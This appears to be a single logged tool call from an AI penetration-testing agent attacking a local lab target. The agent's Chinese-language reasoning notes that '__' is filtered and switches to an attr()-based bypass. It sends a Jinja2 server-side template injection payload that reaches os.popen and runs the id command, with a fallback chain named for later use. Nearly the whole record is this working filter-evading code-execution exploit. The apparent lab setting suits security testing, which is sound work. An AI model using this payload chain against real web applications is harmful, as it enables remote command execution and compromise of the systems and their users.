# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 500错误提示__被过滤，切换attr()绕过链

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回uid=则attr绕过成功，否则继续试lipsum链","directly_call_identifier":"ssti_attr_bypass_chain","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"uid=","method":"GET","query-params":"username={{config|attr('__class__')|attr('__init__')|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')()}}","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32828/"},"human_readable_thought":"500错误提示__被过滤，切换attr()绕过链","next_movements":[{"content":"通过 config.__class__.__init__.__globals__ 链执行 id 命令","id":"ssti_globals_chain_escape","op":"doing"}]}
```

